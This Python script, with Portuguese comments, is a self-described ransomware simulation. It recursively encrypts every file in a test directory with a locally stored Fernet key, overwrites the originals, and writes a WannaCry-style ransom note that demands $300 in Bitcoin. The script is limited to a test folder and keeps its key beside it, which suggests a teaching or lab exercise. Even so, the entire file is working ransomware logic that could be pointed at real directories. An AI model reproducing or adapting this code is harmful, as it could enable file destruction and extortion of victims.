from cryptography.fernet import Fernet
import os

# Caminhos baseados no local do script
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
PROJETO_DIR = os.path.dirname(BASE_DIR)
TESTE_DIR = os.path.join(PROJETO_DIR, "teste_files")
CHAVE_PATH = os.path.join(BASE_DIR, "chave.key")
RESGATE_PATH = os.path.join(BASE_DIR, "mensagem_resgate.txt")

IGNORAR = {"ransoware.py", "descriptografar.py", "mensagem_resgate.txt"}

#Gera uma chave de criptografia e a salva em 'chave.key'.
def gerar_chave():
    chave = Fernet.generate_key()
    with open(CHAVE_PATH, 'wb') as arquivo_chave:
        arquivo_chave.write(chave)
    print(f"Chave de criptografia gerada e salva em '{CHAVE_PATH}'.\n")

#Carrega a chave de criptografia do arquivo 'chave.key'.
def carregar_chave():
    with open(CHAVE_PATH, 'rb') as arquivo_chave:
        return arquivo_chave.read()

#Criptografa o conteúdo de um arquivo usando a chave fornecida.
def criptografar_arquivo(caminho_arquivo, chave):
    fernet = Fernet(chave)
    with open(caminho_arquivo, 'rb') as file:
        dados = file.read()
    dados_criptografados = fernet.encrypt(dados)
    with open(caminho_arquivo, 'wb') as file:
        file.write(dados_criptografados)
    print(f"Arquivo '{caminho_arquivo}' criptografado com sucesso.\n")

#Encontra todos os arquivos em um diretório e seus subdiretórios.
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome not in IGNORAR and not nome.endswith('.key'):
                lista.append(caminho)
    return lista

#Cria a mensagem de resgate em 'mensagem_resgate.txt'.
def criar_mensagem_resgate():
    with open(RESGATE_PATH, 'w', encoding='utf-8') as f:
        f.write("""== Mensagem de Resgate (Estilo WannaCry) ==

Ooops, seus arquivos foram criptografados!

O que aconteceu com meu computador?
Seus arquivos importantes estão criptografados.
Muitos dos seus documentos, fotos, vídeos, bancos de dados e outros arquivos não estão mais acessíveis porque foram criptografados. Talvez você esteja procurando uma maneira de recuperar seus arquivos, mas não perca seu tempo. Ninguém pode recuperar seus arquivos sem o nosso serviço de descriptografia.

Posso recuperar meus arquivos?
Claro. Nós garantimos que você pode recuperar todos os seus arquivos com segurança e facilidade. Mas você não tem muito tempo.
Você pode descriptografar alguns dos seus arquivos de graça. Tente agora clicando em <Decrypt>.
Mas se você quiser descriptografar todos os seus arquivos, precisará pagar.
Você tem apenas 3 dias para enviar o pagamento. Depois disso, o preço dobrará. Além disso, se você não pagar em 7 dias, não poderá mais recuperar seus arquivos para sempre.
Teremos eventos gratuitos para usuários que são tão pobres que não conseguiram pagar em 6 meses.

Como eu pago?
O pagamento é aceito apenas em Bitcoin. Para mais informações, clique em <Sobre o bitcoin>.
Por favor, verifique o preço atual do Bitcoin e compre alguns bitcoins. Para mais informações, clique em <Como comprar bitcoins>.
E envie a quantia correta para o endereço especificado nesta janela.
Após o seu pagamento, clique em <Verificar Pagamento>. Melhor horário para verificar: 9:00 - 11:00 GMT
De segunda a sexta-feira

Envie o equivalente a $300 em bitcoin para este endereço:
teste_da_silva@gmail.com
""")


def main():
    print("\n=== SIMULAÇÃO DE RANSOMWARE ===\n")
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos(TESTE_DIR)

    if not arquivos:
        print(f"Nenhum arquivo encontrado em '{TESTE_DIR}'.")
        return

    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)

    criar_mensagem_resgate()
    print("Todos os arquivos foram criptografados e a mensagem de resgate foi criada.\n")


if __name__ == "__main__":
    main()